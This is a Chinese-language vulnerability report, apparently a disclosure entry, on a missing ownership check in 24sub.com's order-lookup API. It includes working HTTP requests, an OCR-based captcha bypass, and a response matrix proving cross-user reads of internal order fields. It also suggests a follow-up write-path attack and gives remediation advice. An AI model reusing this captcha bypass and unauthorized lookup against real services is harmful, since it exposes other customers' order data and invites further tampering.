# 24sub.com 订单查询零归属校验（跨会话读取完整订单对象）

## 0. 一句话结论
`POST /api/public/orders/lookup` 在通过 `order_lookup` 图形验证码后，**仅按 `orderId` 查库，不校验订单归属或会话绑定**。零 Cookie 查询由另一独立匿名会话创建的订单，返回 200 且与自有单**同构的 52 字段完整订单对象**（`status` / `amountCents` / `paymentMethod` / `submissionAccess` / `adminLocked` / `administratorRetry` / `rechargeBlockedReason` / `sameCardRetryCount` / `userRetryRemaining` / `refundEligible` 等）。不存在同形单稳定 404/40403，证明为逐单精确查询而非兜底。

> 同端点的「captcha OCR 绕过」维度见 kb#27713；本条是**归属校验缺失（IDOR/BOLA）+ 内部字段过度投影**维度。字段数按当次响应 key 计数（本批 52；旧批记为 42，集合随构建/裁剪变化，以现场响应为准）。

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Authorization（不需要任何登录态）。
- 一个已存在的他人订单号（来自客服工单、订单通知邮件、支付跳转 Referer、分享链接等）。订单号为 `SUB + YYMMDDHHMMSS(12 位秒级时间戳) + 22 位十六进制(88 bit)`，随机段不可枚举 → 盲扫不可行。
- python3 + `ddddocr`（`pip install ddddocr`，本例 1.6.1）；`requests(trust_env=False)` 直连（不走平台代理）。
- 串行 ≥2.8s；只做点值抽样，不枚举。

## 2. 复现步骤

### 2.1 取图（零凭据）
```http
GET /api/auth/captcha?purpose=order_lookup HTTP/1.1
Host: 24sub.com
Accept: application/json
Origin: https://24sub.com
Referer: https://24sub.com/orders
```
```json
HTTP 200 / 20775B
{"code":0,"message":"success","data":{
  "mode":"image",
  "challengeId":"de6a7fb9-3125-45f9-b256-cac40f85877e",
  "imageBase64":"iVBORw0KGgo..."}}
```
PNG 15457B，5 位无噪点字符。

### 2.2 离线 OCR + 一致性投票
```python
import base64, ddddocr
# 单方案：ddddocr.DdddOcr(show_ad=False).classification(png_bytes)
# 四方案一致性投票：raw / gray / bin140 / x2 四路分类，4/4 一致才提交
# 本例输出 '47hgs'（tally={'47hgs': 4}）
```
单方案识别率约 40%；失败仅 `400 {"code":40010}`，无 429、无锁定、无 IP 封禁，重取 challenge 重试即可（≤5 次命中率 ≈83%）。

### 2.3 核心：用他人订单号查询（零 Cookie）
```http
POST /api/public/orders/lookup HTTP/1.1
Host: 24sub.com
Content-Type: application/json
Origin: https://24sub.com
Referer: https://24sub.com/orders

{"orderId":"SUB2611111458437AAA65D8A3374918A996",
 "captchaChallengeId":"de6a7fb9-3125-45f9-b256-cac40f85877e",
 "captchaAnswer":"47hgs"}
```
```json
HTTP 200 / 1441B
{"code":0,"message":"success","data":{
  "id":"SUB2611111458437AAA65D8A3374918A996",
  "planName":"ChatGPT Go","planCode":"go","productFamily":"chatgpt",
  "fulfillmentChannel":"activation_code","deliveryType":"recharge",
  "credentialType":"chatgpt_session",
  "amountCents":7900,"currency":"CNY",
  "status":"expired","paymentMethod":"antom_checkout_alipay",
  "createdAt":"2026-11-11 14:58:43","expiresAt":"2026-11-11 15:28:43",
  "failureReason":"本次充值未完成，请稍后重试或联系在线客服处理。",
  "progress":{"percent":100,"currentStep":0,"totalSteps":3,"title":"订单已超时"},
  "submissionAccess":"authorized","adminLocked":false,"administratorRetry":false,
  "rechargeBlockedReason":null,"sameCardRetryCount":0,"sameCardRetryLimit":3,
  "userRetryCount":0,"userRetryLimit":2,"userRetryWindowMinutes":60,"userRetryRemaining":2,
  "refundEligible":false,"refundDeadline":null,"invoiceAvailable":false,
  "invoiceEmailHint":null,"invoiceFeeCents":0,"taxInvoice":null,"syncWarning":null
  /* 共 52 字段 */}
}
```
**关键**：该订单由另一独立匿名会话创建（`notificationEmail=probe5415tamper@fldubai.com`），本请求零 Cookie / 零归属信息，服务端仍返回完整对象，且字段 key 集合与自有单逐项相同（52/52）。

### 2.4 三态/闸门矩阵（缺一不可）

| 场景 | 请求 | 响应 |
|---|---|---|
| 自有单（基线） | 带新 challenge + OCR 答案 | 200 / 1426B，52 字段，amountCents=7900 |
| **他人单（核心）** | 零 Cookie + 他人订单号 | **200 / 1441B，52 字段** |
| 同形不存在单 | 通过 captcha 后查 `SUB2611120000000F3A91C7D50B2E6A84` | **404 / 52B `{"code":40403,"message":"未找到该订单，请检查订单号","data":null}`** |
| 不带 captcha | 只带 orderId | 403 / 75B `{"code":40360,"message":"请先完成安全验证后再查询"}` |
| 伪造/过期 captcha | 任意 challengeId+答案 | 400 `{"code":40010,"message":"验证码错误或已过期，请刷新后重试"}` |
| orderId 格式非法 | 非 8–64 位字母数字/短横线 | 400 `{"code":40000,...}` |

> Cookie 说明：命中后响应下发 `public_captcha_order_lookup`（Secure HttpOnly SameSite=lax Max-Age=86400），但携带该 Cookie 查其它订单仍 403/40360 —— 闸门按「订单号 + challenge」一次性绑定，不存在会话级放行。

## 3. 判据（缺一不可）
1. 他人订单在**零 Cookie**下返回 200，`data` 为完整业务对象。
2. 字段 key 集合与自有单**逐项相同**（本例 52/52），排除「按归属裁剪投影」的假象。
3. 同形不存在单返回 **404/40403**（排除 catch-all / 演示数据 / 恒定兜底）。
4. 不带 captcha 返回 **403/40360**（证明 200 确实发生在闸门之后）。
5. 响应中出现 `submissionAccess` / `adminLocked` / `administratorRetry` / `sameCardRetryCount` / `userRetryRemaining` / `refundEligible` 等内部运营字段。

## 4. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 400/40010 | OCR 识别错或 challenge 已用；**每轮必须重新取图**，challenge 一次性。 |
| 403/40360 | 没带 captcha 字段，或 Cookie 不能跨单放行；逐单重新过验证码。 |
| 404/40403 | 订单号不存在/已清理，或抄错大小写；不是接口失效。 |
| 400/40000 | orderId 格式不符合 8–64 位字母数字/短横线。 |
| 200 但字段少很多 | 命中不同构建/裁剪版本；记录实际 key 集合，别照抄 52。 |
| 走平台 mitm 代理后响应被改写/加壳 | 用 `requests(trust_env=False)` 或 `--noproxy '*'` 直连。 |

## 5. 影响边界（据实，不放大）
- 52 字段中**不存在**买方 email / contact / notificationEmail / phone；`invoiceEmailHint` 恒为 null；本单 `credentialLabel` / `credentialHelpUrl` / `accountHint` 亦为 null。
- 本条为「完整订单业务对象 + 内部运营状态机字段」的跨归属读取，**不含直接 PII，也不含交付凭据**。
- 该接口本身设计为「持有订单号者的匿名查单入口」（前端 `/orders` 页即调用）；缺陷在于服务端把归属无关的查询结果连同面向内部/登录用户的状态机字段一并投影给任意持单号者。
- 仅 1 个他人订单号、1 次读取；未枚举任何真实订单号、未对他人订单发起支付/退款/重试等写操作、未读取任何未支付单的交付凭据。

## 6. 旁路线索（供后续）
- 同一响应中 `submissionAccess=authorized` 与 `canSubmitSession` / `canRetry` 暗示存在「按订单号提交充值会话凭据」的写路径 `POST /api/public/orders/session`；若该写路径同样不校验归属，可向他人订单注入伪造 session（更高价值），值得单独验证。
- `captchaAnswer` 比较对大小写不敏感（OCR 输出含混合大小写仍被判过），可作为识别率放大器。

## 7. 修复建议
1. 订单查询必须绑定归属：登录态 + 订单归属校验，或要求下单时设置的查询口令/凭证，而不是仅凭订单号。
2. 匿名查询的最小投影只保留「已支付/未支付/已超时」等状态，不返回 `submissionAccess` / `adminLocked` / `administratorRetry` / 重试额度 / 退款资格等内部字段。
3. 按 IP + 订单号限速，失败 5 次冷却；验证码加噪点/扭曲或接 Turnstile。